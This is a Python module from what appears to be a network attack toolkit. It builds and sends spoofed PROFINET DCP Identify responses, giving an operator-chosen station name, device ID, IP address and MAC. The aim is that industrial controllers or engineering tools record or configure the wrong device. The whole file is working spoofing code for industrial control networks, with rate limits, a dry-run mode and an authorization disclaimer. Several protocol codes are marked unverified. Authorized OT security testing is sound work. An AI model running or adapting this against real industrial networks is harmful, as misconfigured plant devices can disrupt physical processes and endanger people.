"""PROFINET DCP spoofing: send Identify responses that claim to be a PROFINET device.

PROFINET devices are discovered and configured with the Discovery and Configuration Protocol (DCP). A
DCP client sends an Identify request to a multicast address and each device answers with its identity:
station name, device ID and IP parameters. The client then uses those answers to choose which device to
configure. DCP does not authenticate its messages, so a host that answers an Identify with a false
station name or address can make a tool or a controller record the wrong device.

This module sends DCP Identify responses (FrameID 0xFEFF) from the operator's port, with a station name,
device ID, IP address and source MAC chosen by the operator. The responses are unsolicited: the module
does not listen for Identify requests, so it sends them as a device announcing itself. The effect is seen
on the client: the identity it records, or the device it selects.

Frame layout: Ethernet II, EtherType 0x8892, FrameID 0xFEFF, then the DCP header: service ID (1, Identify =
0x05), service type (1, response = 1), Xid (4), response delay (2), DCP data length (2), then the blocks.
Each block is option (1), suboption (1), block length (2, counts the BlockInfo and the value), BlockInfo (2,
reserved) and the value.

Verified from sources: EtherType 0x8892; FrameIDs 0xFEFD, 0xFEFE and 0xFEFF; Identify service ID 0x05; the
service type values 0 (request) and 1 (response); the Xid as 4 octets; the response delay as 2 octets; the
DCP data length; the Device ID block (option 2, suboption 3, length 6 with the BlockInfo and a 2-octet
vendor ID and a 2-octet device ID); the multicast Identify address 01:0e:cf:00:00:00.

NOT verified against the standard text: the option and suboption codes for the station name and the IP
address, the response delay value to use in a response (the module sends 0), and the padding of odd-length
blocks (the module pads the value to an even length).

Intended only for networks you own or are explicitly authorized to test.
"""

from __future__ import annotations

import ipaddress
import struct
import threading
from collections.abc import Callable
from dataclasses import dataclass, replace
from typing import Any

from scapy.all import Ether, sendp
from scapy.packet import Packet, Raw

from macabre.attacks.common import Runner, normalize_unicast_mac, read_interface_mac, run_command

ETHERTYPE_PROFINET = 0x8892
FRAME_ID_IDENTIFY_RESPONSE = 0xFEFF
SERVICE_ID_IDENTIFY = 0x05
SERVICE_TYPE_RESPONSE = 0x01
RESPONSE_DELAY = 0x0000  # NOT verified: the value a response should carry
OPTION_DEVICE_PROPERTIES = 0x02
SUBOPTION_DEVICE_ID = 0x03
OPTION_NAME_SUBOPTION = (0x02, 0x02)  # NOT verified: station name option and suboption
OPTION_IP_SUBOPTION = (0x01, 0x02)   # NOT verified: IP parameter option and suboption
MAX_NAME_LENGTH = 240  # NOT verified: station name limit; keeps the DCP data length in range
MAX_COUNT = 20
MAX_INTERVAL_SECONDS = 10.0


@dataclass(frozen=True)
class DcpConfig:
    iface: str                          # operator interface, on the PROFINET segment under test
    station_name: str = "MACabre-device"
    vendor_id: int = 0x002A             # 0 to 65535
    device_id: int = 0x0301             # 0 to 65535
    ip_address: str = "192.0.2.50"      # IPv4 address the fake device claims
    destination: str = "ff:ff:ff:ff:ff:ff"  # requester MAC; a broadcast reaches any DCP client
    source_mac: str = ""                # Ethernet source = the device MAC claimed; empty = this interface's MAC
    xid: int = 0x00000001               # transaction ID, 0 to 2^32 - 1
    count: int = 3                      # responses to send, 1 to 20
    interval: float = 1.0               # seconds between responses
    dry_run: bool = False               # build responses but do not send them

    def __post_init__(self) -> None:
        if not self.station_name or len(self.station_name.encode("utf-8")) > MAX_NAME_LENGTH:
            raise ValueError(f"The station name must be between 1 and {MAX_NAME_LENGTH} octets.")
        if not 0 <= self.vendor_id <= 0xFFFF:
            raise ValueError("The vendor ID must be a 16-bit value.")
        if not 0 <= self.device_id <= 0xFFFF:
            raise ValueError("The device ID must be a 16-bit value.")
        ipaddress.IPv4Address(self.ip_address)
        if not 0 <= self.xid <= 0xFFFFFFFF:
            raise ValueError("The Xid must be a 32-bit value.")
        if self.source_mac:
            normalize_unicast_mac(self.source_mac)
        if not 1 <= self.count <= MAX_COUNT:
            raise ValueError(f"The count must be between 1 and {MAX_COUNT}.")
        if not 0 < self.interval <= MAX_INTERVAL_SECONDS:
            raise ValueError(f"The interval must be between 0 and {MAX_INTERVAL_SECONDS:g} seconds.")


@dataclass
class DcpStats:
    frames: int = 0
    source_mac: str = ""
    status: str = ""


def _block(option: int, suboption: int, value: bytes) -> bytes:
    """DCP block: option, suboption, length (BlockInfo plus value), BlockInfo (reserved 2 octets), value.

    The length counts the BlockInfo and the value, not the padding. A padding octet follows an odd-length value;
    the padding rule is NOT verified.
    """
    block = struct.pack(">BBH", option, suboption, 2 + len(value)) + b"\x00\x00" + value
    if len(value) % 2:
        block += b"\x00"
    return block


def build_identify_response_payload(station_name: str, vendor_id: int, device_id: int, ip_address: str,
                                    xid: int) -> bytes:
    """DCP payload after the FrameID: service header, then the Device ID, name and IP blocks."""
    blocks = (
        _block(OPTION_DEVICE_PROPERTIES, SUBOPTION_DEVICE_ID, struct.pack(">HH", vendor_id, device_id))
        + _block(OPTION_NAME_SUBOPTION[0], OPTION_NAME_SUBOPTION[1], station_name.encode("utf-8"))
        + _block(OPTION_IP_SUBOPTION[0], OPTION_IP_SUBOPTION[1],
                 bytes(ipaddress.IPv4Address(ip_address).packed) + bytes(8))  # netmask and gateway left at 0
    )
    header = struct.pack(">BBIHH", SERVICE_ID_IDENTIFY, SERVICE_TYPE_RESPONSE, xid, RESPONSE_DELAY, len(blocks))
    return header + blocks


def build_dcp_frame(source_mac: str, destination: str, station_name: str, vendor_id: int, device_id: int,
                    ip_address: str, xid: int) -> Packet:
    """Ethernet II frame with EtherType 0x8892, FrameID 0xFEFF and the Identify response payload."""
    payload = struct.pack(">H", FRAME_ID_IDENTIFY_RESPONSE) + build_identify_response_payload(
        station_name, vendor_id, device_id, ip_address, xid
    )
    return Ether(src=normalize_unicast_mac(source_mac), dst=destination, type=ETHERTYPE_PROFINET) / Raw(load=payload)


def run_profinet_dcp(
    config: DcpConfig,
    stop_event: threading.Event,
    on_progress: Callable[[DcpStats], None],
    run: Runner | None = None,
    send: Callable[..., Any] | None = None,
) -> DcpStats:
    """Send `count` Identify responses for the configured device, unless `stop_event` is set."""
    run = run or run_command
    send = send or sendp
    mac = normalize_unicast_mac(config.source_mac) if config.source_mac else read_interface_mac(config.iface, run)
    summary = f"station '{config.station_name}', device ID 0x{config.device_id:04x}, IP {config.ip_address}"

    if config.dry_run:
        stats = DcpStats(
            source_mac=mac,
            status=f"Dry run: would send {config.count} DCP Identify response(s) claiming {summary}. Nothing sent.",
        )
        on_progress(replace(stats))
        return stats

    stats = DcpStats(source_mac=mac)
    while not stop_event.is_set() and stats.frames < config.count:
        send(
            build_dcp_frame(mac, config.destination, config.station_name, config.vendor_id, config.device_id,
                            config.ip_address, config.xid),
            iface=config.iface,
            verbose=False,
        )
        stats.frames += 1
        on_progress(replace(stats))
        stop_event.wait(config.interval)
    stats.status = (
        f"Sent {stats.frames} DCP Identify response(s) claiming {summary}. Check the DCP client's device list and any "
        "configuration it sends afterwards."
    )
    on_progress(replace(stats))
    return stats
